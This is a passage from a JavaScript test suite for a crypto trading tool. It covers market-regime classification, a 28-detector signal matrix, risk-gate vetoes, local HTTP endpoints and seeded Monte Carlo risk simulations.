    expect(Regime.classifyFromIndicators(40, 3, 95, 100)).toBe("CHOP");
    expect(Regime.classifyFromIndicators(39.9999, 3, 95, 100)).toBe("BEAR");
    // ATR% exactly 5 is NOT high vol; 5.0001 is.
    expect(Regime.classifyFromIndicators(50, 5, 100, 100)).toBe("CHOP");
    expect(Regime.classifyFromIndicators(50, 5.0001, 100, 100)).toBe("HIGH_VOL");
    // High RSI with price exactly on the SMA is not a bull trend.
    expect(Regime.classifyFromIndicators(70, 3, 100, 100)).toBe("CHOP");
    // HIGH_VOL beats everything else.
    expect(Regime.classifyFromIndicators(90, 6, 110, 100)).toBe("HIGH_VOL");
  });

  it("classifyCandles throws below 2 bars; the 30-bar minimum lives in fetch/evaluate, not the pure classifier", () => {
    expect(() => Regime.classifyCandles({ close: [100], high: [100], low: [100], timestamp: [1] })).toThrow("Not enough candles");
    // 10 bars still classifies (RSI defaults to 50, SMA falls back to the
    // last price) — the guard is in fetchCandles (min 30) and in the
    // matrix evaluate() below. Pinned so a silent change is visible.
    expect(Regime.classifyCandles(candlesFrom(risingCloses().slice(0, 10))).regime).toBe("CHOP");
    const m = new MarketForceMatrix({ now: () => 1700000000000 });
    const short = m.evaluate({ symbol: "BTC", candles: candlesFrom(risingCloses().slice(0, 10)) });
    expect(short.status).toBe("unavailable");
    expect(short.detectors).toEqual([]);
  });

  it("classifySeries last bar agrees with classifyCandles on the same candles", () => {
    const up = risingCandles();
    expect(Regime.classifySeries(up).regime[39]).toBe("BULL");
    expect(Regime.classifyCandles(up).regime).toBe("BULL");
    const down = candlesFrom(fallingCloses());
    expect(Regime.classifySeries(down).regime[39]).toBe("BEAR");
    expect(Regime.classifyCandles(down).regime).toBe("BEAR");
    // Bars before the indicators exist are null, never a guessed label.
    expect(Regime.classifySeries(up).regime.slice(0, 14).every((v) => v === null)).toBe(true);
  });

  it("confidenceFor pins: margin heuristic in [0.5, 0.9], +0.05 only when the 24h return agrees", () => {
    expect(Regime.confidenceFor("BULL", { rsi: 80, atrPercent: 3, trend: 5 }, null)).toBe(0.7);
    expect(Regime.confidenceFor("BULL", { rsi: 100, atrPercent: 3, trend: 10 }, null)).toBe(0.9);
    expect(Regime.confidenceFor("HIGH_VOL", { rsi: 50, atrPercent: 12, trend: 0 }, null)).toBe(0.9);
    expect(Regime.confidenceFor("CHOP", { rsi: 50, atrPercent: 2, trend: 0 }, null)).toBe(0.5);
    expect(Regime.confidenceFor("BULL", { rsi: 80, atrPercent: 3, trend: 5 }, 5)).toBe(0.75);
    expect(Regime.confidenceFor("BULL", { rsi: 80, atrPercent: 3, trend: 5 }, -5)).toBe(0.7);
    expect(Regime.confidenceFor("BEAR", { rsi: 20, atrPercent: 3, trend: -5 }, -5)).toBe(0.75);
  });

  it("strategy/method gates: allowed, vetoed, and unknown-is-skipped (never a pass)", () => {
    expect(Regime.gateStrategy("rsi-strategy", "CHOP")).toEqual({ allowed: true, skipped: false, reason: "rsi-strategy allowed in CHOP" });
    expect(Regime.gateStrategy("rsi-strategy", "BULL").allowed).toBe(false);
    expect(Regime.gateStrategy("sma-crossover", "BULL").allowed).toBe(true);
    expect(Regime.gateStrategy("sma-crossover", "CHOP").allowed).toBe(false);
    expect(Regime.gateStrategy("validated-trend", "HIGH_VOL").allowed).toBe(false);
    expect(Regime.gateStrategy("no-such-strategy", "BULL")).toEqual({ allowed: true, skipped: true, reason: "strategy no-such-strategy has no gate entry — gate skipped, not passed" });
    expect(Regime.gateStrategy("rsi-strategy", null).skipped).toBe(true);
    expect(Regime.gateMethod("PERP LONG", "BULL").allowed).toBe(true);
    expect(Regime.gateMethod("PERP LONG", "CHOP").allowed).toBe(false);
    expect(Regime.gateMethod("HOLD", "HIGH_VOL").allowed).toBe(true);
    expect(Regime.allowedMethods("BULL")).toContain("PERP LONG");
    expect(Regime.allowedMethods("HIGH_VOL").includes("PERP LONG")).toBe(false);
    expect(Regime.allowedMethods("CHOP")).toContain("HOLD");
    expect(Regime.allowedMethods(null).length).toBe(6);
  });

  // ── classifySymbol: stale-feed refusal, transitions ───────────────────

  it("classifySymbol refuses on a stale spot feed and never fetches candles", async () => {
    const svc = new Regime.RegimeService({
      dataFeedService: { requireFresh: () => ({ ok: false, detail: "spot stale: age 999999ms" }) },
      fetchImpl: async () => { throw new Error("fetch must not be called on a stale feed"); },
    });
    const r = await svc.classifySymbol("BTC");
    expect(r.status).toBe("stale");
    expect(r.regime).toBe(null);
    expect(r.confidence).toBe(null);
  });

  it("classifySymbol classifies from a fake CoinGecko OHLC fetch and records the transition", async () => {
    const tmpCache = fs.mkdtempSync(path.join(os.tmpdir(), "regime-cache-"));
    const prevCacheDir = process.env.TA_CACHE_DIR;
    process.env.TA_CACHE_DIR = tmpCache;
    try {
      const ohlc = (closes) => closes.map((c, i) => [1700000000000 + i * 3600000, c, c * 1.002, c * 0.998, c]);
      let call = 0;
      const svc = new Regime.RegimeService({
        cacheMs: 0,
        dataFeedService: { requireFresh: () => ({ ok: true, detail: "spot fresh" }) },
        fetchImpl: async () => {
          call += 1;
          const rows = call === 1 ? ohlc(risingCloses()) : ohlc(fallingCloses());
          return { ok: true, json: async () => rows };
        },
      });
      const first = await svc.classifySymbol("BTC", { fresh: true });
      expect(first.status).toBe("fresh");
      expect(first.regime).toBe("BULL");
      expect(first.source).toBe("coingecko:ohlc");
      expect(first.allowedMethods).toContain("PERP LONG");
      expect(svc.getLast("BTC")).toBe("BULL");
      const second = await svc.classifySymbol("BTC", { fresh: true });
      expect(second.regime).toBe("BEAR");
      expect(svc.getLast("BTC")).toBe("BEAR");
      const hist = svc.getHistory("BTC");
      expect(hist.length).toBe(1);
      expect(hist[0].from).toBe("BULL");
      expect(hist[0].to).toBe("BEAR");
    } finally {
      process.env.TA_CACHE_DIR = prevCacheDir;
      fs.rmSync(tmpCache, { recursive: true, force: true });
    }
  });

  it("classifySymbol refuses an unmapped symbol instead of guessing an asset", async () => {
    const svc = new Regime.RegimeService({
      dataFeedService: { requireFresh: () => ({ ok: true, detail: "spot fresh" }) },
    });
    let threw = null;
    try { await svc.classifySymbol("DOGE"); } catch (e) { threw = e; }
    expect(threw !== null).toBe(true);
    expect(threw.message).toContain("no CoinGecko id mapped");
  });

  // ── Market Force Matrix ──────────────────────────────────────────────

  it("registry is 28 detectors in 6 categories with the documented counts", () => {
    expect(DETECTORS.length).toBe(28);
    const byCat = {};
    DETECTORS.forEach((d) => { byCat[d.category] = (byCat[d.category] || 0) + 1; });
    expect(byCat).toEqual({
      "Price structure": 5, "Momentum": 9, "Volatility": 4,
      "Liquidity": 4, "Order flow": 1, "Derivatives": 5,
    });
    // Whale/on-chain, sentiment, arbitrage and macro have no feed, so no
    // detector exists for them — documented, not faked.
    expect(DETECTORS.some((d) => ["Whale", "Sentiment", "Arbitrage", "Macro"].includes(d.category))).toBe(false);
  });

  it("fires the expected detectors on rising candles + a full fresh snapshot, and not the ones that should stay quiet", () => {
    const m = new MarketForceMatrix({ now: () => 1700000000000 });
    const r = m.evaluate({ symbol: "BTC", candles: risingCandles(), snapshot: fullSnapshot() });
    expect(r.status).toBe("fresh");
    expect(r.regime).toBe("BULL");
    expect(r.counts.total).toBe(28);
    const fired = r.detectors.map((d) => d.id);
    for (const id of ["higher_highs", "rsi_overbought", "rsi_bullish", "macd_bullish", "trend_strength",
      "orderbook_imbalance", "bid_wall", "volume_spike", "funding_extreme", "liquidation_cluster_long"]) {
      expect(fired).toContain(id);
    }
    // Quiet on this fixture: spread is only 3.3 bps, OI has no baseline yet.
    expect(fired.includes("spread_expansion")).toBe(false);
    expect(fired.includes("oi_surge")).toBe(false);
    expect(fired.includes("oi_collapse")).toBe(false);
    expect(fired.includes("rsi_oversold")).toBe(false);
    expect(fired.includes("ma_trend_down")).toBe(false);
    // Directions follow the observation, not the regime.
    const byId = {};
    r.detectors.forEach((d) => { byId[d.id] = d; });
    expect(byId.rsi_overbought.direction).toBe("SHORT");
    expect(byId.funding_extreme.direction).toBe("SHORT");
    expect(byId.liquidation_cluster_long.direction).toBe("SHORT");
    expect(byId.orderbook_imbalance.direction).toBe("LONG");
  });

  it("every firing detector emits the full 8-field schema with bounded confidence", () => {
    const m = new MarketForceMatrix({ now: () => 1700000000000 });
    const r = m.evaluate({ symbol: "BTC", candles: risingCandles(), snapshot: fullSnapshot() });
    expect(r.detectors.length).toBeGreaterThan(0);
    for (const d of r.detectors) {
      for (const f of ["id", "name", "asset", "direction", "magnitude", "confidence", "timestamp", "provenance", "horizon", "reliability", "category"]) {
        expect(d[f] !== undefined && d[f] !== null).toBe(true);
      }
      expect(["LONG", "SHORT", "NEUTRAL"]).toContain(d.direction);
      expect(d.confidence).toBeGreaterThanOrEqual(0.5);
      expect(d.confidence).toBeLessThanOrEqual(0.9);
      expect(d.reliability).toBe(1.0);
      expect(d.provenance).toBe("trade-arena:matrix:" + d.id);
      expect(d.asset).toBe("BTC");
      expect(d.timestamp).toBe(1700000000000);
    }
    expect(r.registry.length).toBe(28);
    r.registry.forEach((entry) => {
      expect(entry.fired).toBe(r.detectors.some((d) => d.id === entry.id));
    });
  });

  it("missing snapshot only removes the feed detectors; candle detectors still run", () => {
    const m = new MarketForceMatrix({ now: () => 1700000000000 });
    const r = m.evaluate({ symbol: "BTC", candles: risingCandles(), snapshot: null });
    expect(r.status).toBe("fresh");
    const fired = r.detectors.map((d) => d.id);
    expect(fired).toContain("rsi_overbought");
    expect(fired).toContain("volume_spike");
    expect(fired.includes("funding_extreme")).toBe(false);
    expect(fired.includes("orderbook_imbalance")).toBe(false);
    expect(fired.includes("liquidation_cluster_long")).toBe(false);
    expect(r.inputs.feeds.funding).toBe("unavailable");
  });

  it("no candles means unavailable with an empty detector list and a full unfired registry", () => {
    const m = new MarketForceMatrix({ now: () => 1700000000000 });
    const r = m.evaluate({ symbol: "BTC", candles: null, snapshot: fullSnapshot() });
    expect(r.status).toBe("unavailable");
    expect(r.regime).toBe(null);
    expect(r.detectors).toEqual([]);
    expect(r.counts.firing).toBe(0);
    expect(r.registry.every((e) => e.fired === false)).toBe(true);
  });

  it("OI surge/collapse need a baseline: first read stores it, the next read fires", () => {
    const m = new MarketForceMatrix({ now: () => 1700000000000 });
    const first = m.evaluate({ symbol: "BTC", candles: risingCandles(), snapshot: fullSnapshot() });
    expect(first.detectors.map((d) => d.id).includes("oi_surge")).toBe(false);
    expect(m.getOiBaseline("BTC")).toBe(1000000000);
    const up = m.evaluate({
      symbol: "BTC", candles: risingCandles(),
      snapshot: fullSnapshot({ openInterest: { status: "fresh", value: { oiUsd: 1200000000 }, source: "okx", fetchedAt: 1700000000000 } }),
    });
    expect(up.detectors.map((d) => d.id)).toContain("oi_surge");
    const down = m.evaluate({
      symbol: "BTC", candles: risingCandles(),
      snapshot: fullSnapshot({ openInterest: { status: "fresh", value: { oiUsd: 900000000 }, source: "okx", fetchedAt: 1700000000000 } }),
    });
    // Baseline is now the 1.2B read, so 0.9B is a 25% collapse.
    expect(down.detectors.map((d) => d.id)).toContain("oi_collapse");
  });

  it("reliability is input quality: 0.7 on degraded (reconstructed) candles, 1.0 on fresh OHLC", () => {
    const m = new MarketForceMatrix({ now: () => 1700000000000 });
    const degraded = m.evaluate({ symbol: "BTC", candles: risingCandles({ degraded: true }), snapshot: null });
    expect(degraded.status).toBe("fresh");
    expect(degraded.detectors.length).toBeGreaterThan(0);
    expect(degraded.detectors.every((d) => d.reliability === 0.7)).toBe(true);
  });

  it("funding scales a 1h rate x8 before comparing to the 0.1%/8h threshold", () => {
    const m = new MarketForceMatrix({ now: () => 1700000000000 });
    const oneHour = m.evaluate({
      symbol: "BTC", candles: risingCandles(),
      snapshot: fullSnapshot({ funding: { status: "fresh", value: { rate: 0.0002, per: "1h" }, source: "hyperliquid", fetchedAt: 1700000000000 } }),
    });
    expect(oneHour.detectors.map((d) => d.id)).toContain("funding_extreme");
    const tiny = m.evaluate({
      symbol: "BTC", candles: risingCandles(),
      snapshot: fullSnapshot({ funding: { status: "fresh", value: { rate: 0.00005, per: "1h" }, source: "hyperliquid", fetchedAt: 1700000000000 } }),
    });
    expect(tiny.detectors.map((d) => d.id).includes("funding_extreme")).toBe(false);
  });

  // ── Risk gate wiring ─────────────────────────────────────────────────

  it("risk service vetoes a strategy outside its allowed regimes, passes inside, skips when unknown", () => {
    const file = path.join(os.tmpdir(), "risk-p3-test-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".json");
    const svc = new RiskManagementService({ stateFile: file });
    const trade = (extra) => ({
      botId: "b1", sizeUsd: 10, token: "WETH", entryPrice: 2500,
      stopLossPrice: 2375, requireStopLoss: true, leverage: 1,
      positions: [], dataValid: true, dataTimestamp: Date.now(), ...extra,
    });
    try {
      const veto = svc.evaluateTrade(trade({ strategyId: "rsi-strategy", regime: "BULL" }));
      expect(veto.approved).toBe(false);
      expect(veto.reasons).toContain("REGIME_GATE");
      expect(veto.checks.regimeGate.passed).toBe(false);

      const pass = svc.evaluateTrade(trade({ strategyId: "rsi-strategy", regime: "CHOP" }));
      expect(pass.approved).toBe(true);
      expect(pass.checks.regimeGate.passed).toBe(true);
      expect(pass.checks.regimeGate.skipped).toBe(undefined);

      const pass2 = svc.evaluateTrade(trade({ strategyId: "sma-crossover", regime: "BEAR" }));
      expect(pass2.approved).toBe(true);

      const skippedNoRegime = svc.evaluateTrade(trade({ strategyId: "rsi-strategy" }));
      expect(skippedNoRegime.approved).toBe(true);
      expect(skippedNoRegime.checks.regimeGate.skipped).toBe(true);

      const skippedUnknown = svc.evaluateTrade(trade({ strategyId: "no-such-strategy", regime: "BULL" }));
      expect(skippedUnknown.approved).toBe(true);
      expect(skippedUnknown.checks.regimeGate.skipped).toBe(true);
    } finally {
      for (const f of [file, file + ".tmp"]) { try { fs.unlinkSync(f); } catch (e) { /* already gone */ } }
    }
  });

  // ── Worker wiring ────────────────────────────────────────────────────

  it("worker reads the regime from the injected regime service and fails open to null", async () => {
    const worker = require("./services/AutonomousWorker");
    try {
      worker.setRegimeService({ classifySymbol: async () => ({ status: "fresh", regime: "BEAR" }) });
      expect(await worker.getRegimeForToken("WETH")).toBe("BEAR");
      worker.setRegimeService({ classifySymbol: async () => ({ status: "stale", regime: null }) });
      expect(await worker.getRegimeForToken("WETH")).toBe(null);
      worker.setRegimeService({ classifySymbol: async () => { throw new Error("feed down"); } });
      expect(await worker.getRegimeForToken("WETH")).toBe(null);
    } finally {
      worker.setRegimeService(null);
    }
  });

  // ── HTTP endpoints ───────────────────────────────────────────────────

  it("serves the regime and matrix endpoints, 503 when the regime is stale or unsourceable", async () => {
    const app = require("./server.js");
    const origRegime = app.regimeService;
    const origMatrix = app.forceMatrix;
    const origFeed = app.dataFeedService;
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      const freshRegime = {
        classifySymbol: async (sym) => ({
          status: "fresh", symbol: sym, regime: "BULL", confidence: 0.7,
          indicators: { rsi: 80, atrPercent: 2, price: 60000, sma: 55000 },
          return24hPct: 3, candles: 720, window: { from: 1, to: 2 },
          source: "coingecko:ohlc", degraded: false, feedHealth: { ok: true },
          at: 999999999000, allowedMethods: ["SPOT LONG", "SPOT SHORT", "YIELD FARM", "PERP LONG", "PERP SHORT", "HOLD"],
        }),
        getCandles: async () => ({ candles: risingCandles(), source: "fake", degraded: false, fromCache: false }),
      };
      const fakeFeed = {
        requireFresh: () => ({ ok: true, detail: "spot fresh" }),
        getSnapshot: async (symbol) => ({ symbol, ...fullSnapshot() }),
      };
      const fakeMatrix = {
        // NOTE: the endpoint calls evaluate() WITHOUT await (the real
        // MarketForceMatrix.evaluate is synchronous), so this fake must be
        // sync too — an async fake returns a promise, which has no .status
        // and 503s.
        evaluate: () => ({
          symbol: "BTC", at: 999999999000, status: "fresh", regime: "BULL", regimeConfidence: 0.7,
          inputs: { candles: { count: 40, degraded: false, source: "fake" }, feeds: {} },
          detectors: [{ id: "rsi_overbought", name: "RSI Overbought", asset: "BTC", direction: "SHORT", magnitude: 30, confidence: 0.8, timestamp: 999999999000, provenance: "trade-arena:matrix:rsi_overbought", horizon: "24h", reliability: 1.0, category: "Momentum" }],
          registry: [], counts: { total: 28, firing: 1, byCategory: { Momentum: 1 } },
        }),
      };
      app.setRegimeService(freshRegime);
      app.setDataFeedService(fakeFeed);
      app.setForceMatrix(fakeMatrix);

      let r = await fetch(base + "/api/market/regime/BTC");
      expect(r.status).toBe(200);
      const reg = await r.json();
      expect(reg.success).toBe(true);
      expect(reg.regime.regime).toBe("BULL");
      expect(reg.regime.allowedMethods).toContain("PERP LONG");
      expect(reg.regime.symbol).toBe("BTC");

      r = await fetch(base + "/api/market/matrix/BTC");
      expect(r.status).toBe(200);
      const mat = await r.json();
      expect(mat.success).toBe(true);
      expect(mat.matrix.regime).toBe("BULL");
      expect(mat.matrix.detectors[0].id).toBe("rsi_overbought");

      // Stale regime -> 503, never a guessed label.
      app.setRegimeService({
        classifySymbol: async (sym) => ({ status: "stale", symbol: sym, regime: null, reason: "spot stale" }),
        getCandles: async () => { throw new Error("not used"); },
      });
      r = await fetch(base + "/api/market/regime/BTC");
      expect(r.status).toBe(503);
      expect((await r.json()).error).toBe("REGIME_UNAVAILABLE");

      // classifySymbol throwing -> 503 as well.
      app.setRegimeService({
        classifySymbol: async () => { throw new Error("coingecko down"); },
        getCandles: async () => { throw new Error("coingecko down"); },
      });
      r = await fetch(base + "/api/market/regime/BTC");
      expect(r.status).toBe(503);
      expect((await r.json()).error).toBe("REGIME_UNAVAILABLE");

      // Matrix with unsourceable candles -> 503.
      app.setForceMatrix(origMatrix);
      r = await fetch(base + "/api/market/matrix/BTC");
      expect(r.status).toBe(503);
      expect((await r.json()).error).toBe("MATRIX_UNAVAILABLE");
    } finally {
      app.setRegimeService(origRegime);
      app.setForceMatrix(origMatrix);
      app.setDataFeedService(origFeed);
      await new Promise((resolve) => srv.close(resolve));
    }
  });

  // ── Client wiring + consolidation ────────────────────────────────────

  it("index.html loads RegimeService before the lab files, gates methods, and shows the matrix", () => {
    const html = fs.readFileSync(path.join(__dirname, "index.html"), "utf8");
    const svcTag = html.indexOf('<script src="services/RegimeService.js"');
    const crucibleTag = html.indexOf('<script src="crucible-test.js"');
    expect(svcTag).toBeGreaterThan(-1);
    expect(crucibleTag).toBeGreaterThan(-1);
    expect(svcTag).toBeLessThan(crucibleTag);
    expect(html).toContain("/api/market/regime/");
    expect(html).toContain("/api/market/matrix/");
    expect(html).toContain("gateMethod(");
    expect(html).toContain("renderForceMatrix");
    expect(html).toContain("Regime gate:");
    // The vol agent prompt now uses the canonical taxonomy.
    expect(html).toContain('"BULL|BEAR|CHOP|HIGH_VOL"');
    // The regime table columns are canonical, not the old TREND/CHOP/THIN.
    expect(html).toContain("<th>BULL</th><th>BEAR</th><th>CHOP</th><th>HIGH_VOL</th>");
  });

  it("the old regime copies now delegate to the one service", () => {
    const ct = require("./crucible-test.js");
    expect(ct.validateAllRegimes().passed).toBe(true);
    expect(ct.classifyRegime(75, 2, 110, 100)).toBe("BULL");
    expect(ct.classifyRegime(35, 2, 100, 105)).toBe("BEAR");
    const lab = require("./regime-strategy-lab.js");
    const up = risingCandles();
    expect(lab.regimeSeries(up).regime[39]).toBe("BULL");
    expect(lab.buildFeatures(up).regime[39]).toBe("BULL");
    // The third taxonomy is gone.
    expect(fs.existsSync(path.join(__dirname, "src/validation/regime.ts"))).toBe(false);
  });
});

describe("Phase 6 — Monte Carlo Market Simulation", () => {
  const MC = require("./services/MonteCarloService.js");
  const fs = require("fs");
  const os = require("os");
  const path = require("path");
  const RiskManagementService = require("./services/RiskManagementService");

  // Deterministic normal-ish returns: Box-Muller on a seeded PRNG.
  function normalReturns(n, mean, sd, seed) {
    const rng = MC.mulberry32(seed);
    const out = [];
    for (let i = 0; i < n; i++) {
      const u1 = Math.max(rng(), 1e-9), u2 = rng();
      out.push(mean + sd * Math.sqrt(-2 * Math.log(u1)) * Math.cos(2 * Math.PI * u2));
    }
    return out;
  }

  // 180 rising 4h candles (seeded) — enough for classifyCandles + the sim.
  function mcCandles() {
    const rng = MC.mulberry32(99);
    const closes = [60000];
    for (let i = 1; i < 180; i++) closes.push(closes[i - 1] * Math.exp(0.0005 + 0.012 * (rng() * 2 - 1)));
    return {
      close: closes,
      high: closes.map((c) => c * 1.005),
      low: closes.map((c) => c * 0.995),
      timestamp: closes.map((_, i) => 1700000000000 + i * 14400000),
    };
  }

  function freshRiskService() {
    const file = path.join(os.tmpdir(), "risk-p6-test-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".json");
    const svc = new RiskManagementService({ stateFile: file });
    return { svc, file };
  }

  function cleanupRisk(file) {
    for (const f of [file, file + ".tmp"]) {
      try { fs.unlinkSync(f); } catch (e) { /* already gone */ }
    }
  }

  function goodTrade(extra = {}) {
    return {
      botId: "b1", sizeUsd: 10, token: "WETH", entryPrice: 2500,
      stopLossPrice: 2375, requireStopLoss: true, leverage: 1,
      positions: [], dataValid: true, dataTimestamp: Date.now(), ...extra,
    };
  }

  // ── Pure simulation ────────────────────────────────────────────────

  it("is deterministic per seed and differs across seeds", () => {
    const rets = normalReturns(200, 0.001, 0.02, 7);
    const a = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 2000, seed: 123 });
    const b = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 2000, seed: 123 });
    const c = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 2000, seed: 124 });
    expect(JSON.stringify(a.scenarios.base.terminalReturn.percentiles)).toBe(JSON.stringify(b.scenarios.base.terminalReturn.percentiles));
    expect(JSON.stringify(a.scenarios.base.terminalReturn.percentiles) === JSON.stringify(c.scenarios.base.terminalReturn.percentiles)).toBe(false);
  });

  it("terminal distribution matches the analytic FHS moments of its own sample", () => {
    const rets = normalReturns(2000, 0.002, 0.02, 11);
    const mu = MC.mean(rets), sd = MC.std(rets);
    const sim = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 20000, seed: 5 });
    const p = sim.scenarios.base.terminalReturn.percentiles;
    // E[log terminal] ≈ 30*mu; median simple return ≈ exp(30*mu - 0.5*30*sd²) - 1.
    const expectedMedian = Math.exp(30 * mu - 0.5 * 30 * sd * sd) - 1;
    expect(Math.abs(p.p50 - expectedMedian)).toBeLessThan(0.05);
    // Terminal std ≈ sqrt(30) * sd.
    expect(Math.abs(sim.scenarios.base.terminalReturn.std - Math.sqrt(30) * sd)).toBeLessThan(0.04);
    expect(p.p5).toBeLessThan(p.p50);
    expect(p.p50).toBeLessThan(p.p95);
  });

  it("expected shortfall is the mean loss beyond VaR, hand-computed", () => {
    // 100 one-step paths with terminal returns -0.20, -0.196, ..., +0.196.
    const paths = [];
    for (let i = 0; i < 100; i++) paths.push([Math.log(1 + (-0.20 + 0.004 * i))]);
    const s = MC.summarisePaths(paths, 2190);
    expect(s.terminalReturn.percentiles.p5).toBeWithin(-0.1802, 1e-9);
    expect(s.var95).toBeWithin(0.1802, 1e-9);
    expect(s.expectedShortfall95).toBeWithin(0.192, 1e-9);
    expect(s.expectedShortfall95).toBeGreaterThanOrEqual(s.var95);
    expect(s.var99).toBeWithin(0.19604, 1e-9);
    expect(s.expectedShortfall99).toBeWithin(0.20, 1e-9);
    expect(s.upsideProb).toBeWithin(0.49, 1e-9);
    expect(s.terminalReturn.percentiles.p50).toBeWithin(-0.002, 1e-9);
    expect(s.drawdown.median).toBeWithin(0.002, 1e-9);
    expect(s.terminalReturn.ci95[0]).toBeLessThan(s.terminalReturn.percentiles.p50);
    expect(s.terminalReturn.ci95[1]).toBeGreaterThan(s.terminalReturn.percentiles.p50);
    expect(s.probLoseHalf).toBe(0);
    expect(s.probDouble).toBe(0);
  });

  it("jump scenario fattens the left tail; crash scenario deepens drawdowns", () => {
    const rets = normalReturns(500, 0.001, 0.02, 21);
    const base = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 5000, seed: 9, scenario: "base" });
    const jump = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 5000, seed: 9, scenario: "jump", jumpProb: 0.5 });
    const crash = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 5000, seed: 9, scenario: "crash" });
    expect(jump.scenarios.jump.terminalReturn.percentiles.p1).toBeLessThan(base.scenarios.base.terminalReturn.percentiles.p1);
    expect(crash.scenarios.crash.drawdown.median).toBeGreaterThan(base.scenarios.base.drawdown.median);
    expect(crash.scenarios.crash.terminalReturn.percentiles.p1).toBeLessThan(base.scenarios.base.terminalReturn.percentiles.p1);
    const all = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 1000, seed: 9, scenario: "all" });
    expect(Object.keys(all.scenarios).sort()).toEqual(["base", "crash", "jump"]);
  });

  it("volatility cone is ordered, non-negative, and near the input vol", () => {
    const rets = normalReturns(500, 0, 0.02, 31);
    const sim = MC.simulateSingle({ returns: rets, horizonSteps: 30, paths: 5000, seed: 4 });
    const cone = sim.scenarios.base.volatilityCone;
    expect(cone.map((c) => c.horizonSteps)).toEqual([1, 5, 10, 20, 30]);
    for (const c of cone) {
      expect(c.annualisedVol.p5).toBeLessThanOrEqual(c.annualisedVol.p50);
      expect(c.annualisedVol.p50).toBeLessThanOrEqual(c.annualisedVol.p95);
      expect(c.annualisedVol.p5).toBeGreaterThanOrEqual(0);
    }
    // Annualised vol of 0.02 per 4h bar ≈ 0.02 * sqrt(2190) ≈ 0.94.
    expect(Math.abs(cone[cone.length - 1].annualisedVol.p50 - 0.94)).toBeLessThan(0.3);
  });

  it("regime vol scale follows the current regime's realised vol, clamped", () => {
    // 100 returns: ±0.02 for the first 50, ±0.04 for the last 50.
    const rets = [];
    for (let i = 0; i < 100; i++) rets.push((i % 2 ? 1 : -1) * (i < 50 ? 0.02 : 0.04));
    const labels = new Array(101).fill(null);
    for (let i = 0; i <= 50; i++) labels[i] = "CHOP";
    for (let i = 51; i <= 100; i++) labels[i] = "HIGH_VOL";
    const overall = Math.sqrt((50 * 0.0004 + 50 * 0.0016) / 100); // 0.0316
    const hi = MC.regimeVolScale(rets, labels, "HIGH_VOL");
    expect(hi.scale).toBeWithin(0.04 / overall, 1e-9);
    expect(hi.regimeBars).toBe(50);
    expect(hi.reason).toBe("ok");
    const chop = MC.regimeVolScale(rets, labels, "CHOP");
    expect(chop.scale).toBeWithin(0.02 / overall, 1e-9);
    // Too few in-regime bars -> scale 1 with a reason, never a guess.
    const thin = MC.regimeVolScale(rets.slice(0, 40), labels.slice(0, 41), "HIGH_VOL");
    expect(thin.scale).toBe(1);
    expect(thin.reason).toBe("insufficient-regime-bars");
  });

  it("portfolio joint bootstrap recovers the input correlation and diversifies", () => {
    const rng = MC.mulberry32(3);
    const rA = [], rB = [];
    for (let i = 0; i < 200; i++) {
      const u1 = Math.max(rng(), 1e-9), u2 = rng();
      const z1 = Math.sqrt(-2 * Math.log(u1)) * Math.cos(2 * Math.PI * u2);
      const z2 = 0.8 * z1 + 0.6 * Math.sqrt(-2 * Math.log(Math.max(rng(), 1e-9))) * Math.cos(2 * Math.PI * rng());
      rA.push(0.02 * z1);
      rB.push(0.02 * z2);
    }
    const pf = MC.simulatePortfolio({ series: { BTC: rA, ETH: rB }, weights: { BTC: 0.6, ETH: 0.4 }, horizonSteps: 30, paths: 10000, seed: 11 });
    expect(Math.abs(pf.correlation.matrix.BTC.ETH - 0.8)).toBeLessThan(0.1);
    const single = MC.simulateSingle({ returns: rA, horizonSteps: 30, paths: 10000, seed: 11 });
    expect(pf.scenarios.base.terminalReturn.std).toBeLessThan(single.scenarios.base.terminalReturn.std);
    expect(pf.correlation.symbols).toEqual(["BTC", "ETH"]);
  });

  it("validates inputs instead of simulating on junk", () => {
    expect(() => MC.simulateSingle({ returns: [0.01, 0.02] })).toThrow("at least 30");
    expect(() => MC.simulateSingle({ returns: normalReturns(100, 0, 0.02, 1), horizonSteps: 0 })).toThrow("horizonSteps");
    expect(() => MC.simulateSingle({ returns: normalReturns(100, 0, 0.02, 1), paths: 50 })).toThrow("paths");
    expect(() => MC.simulateSingle({ returns: normalReturns(100, 0, 0.02, 1), scenario: "moon" })).toThrow("scenario");
    expect(() => MC.simulatePortfolio({ series: { BTC: normalReturns(100, 0, 0.02, 1) }, weights: { BTC: 1 } })).toThrow("at least 2 assets");
    expect(() => MC.simulatePortfolio({
      series: { BTC: normalReturns(100, 0, 0.02, 1), ETH: normalReturns(100, 0, 0.02, 2) },
      weights: { BTC: 0.6, ETH: 0.6 },
    })).toThrow("sum to 1");
    expect(() => MC.simulateFromCandles({ symbol: "BTC", candles: { close: [1, 2] } })).toThrow("Not enough candles");
  });

  it("simulateFromCandles classifies the regime from the same candles it simulates", () => {
    const res = MC.simulateFromCandles({ symbol: "BTC", candles: mcCandles(), horizonSteps: 30, paths: 1000, seed: 5, scenario: "base" });
    expect(["BULL", "BEAR", "CHOP", "HIGH_VOL"].includes(res.inputs.regime)).toBe(true);
    expect(res.inputs.regime).toBe("CHOP"); // seeded candles: RSI ~47, ATR% ~1.3
    expect(res.inputs.regimeVolScaleReason).toBe("ok");
    expect(res.scenarios.base.terminalReturn.percentiles.p5).toBeLessThan(res.scenarios.base.terminalReturn.percentiles.p95);
    expect(res.disclaimer).toContain("not a prediction");
    expect(res.kind).toBe("monte-carlo-simulation");
  });

  // ── Slot-machine risk suitability (Dan's criterion, 30 Nov) ───────────

  it("pins the pokie volatility-index benchmark to its cited source", () => {
    const b = MC.SLOT_MACHINE_BENCHMARK;
    expect(b.value).toBe(14);
    expect(b.range).toEqual([14, 22]);
    expect(b.source).toContain("Harrigan (2009)");
    expect(b.metric).toContain("standard deviation of net return per $1 staked per spin");
    expect(b.caveat).toContain("Ontario");
  });

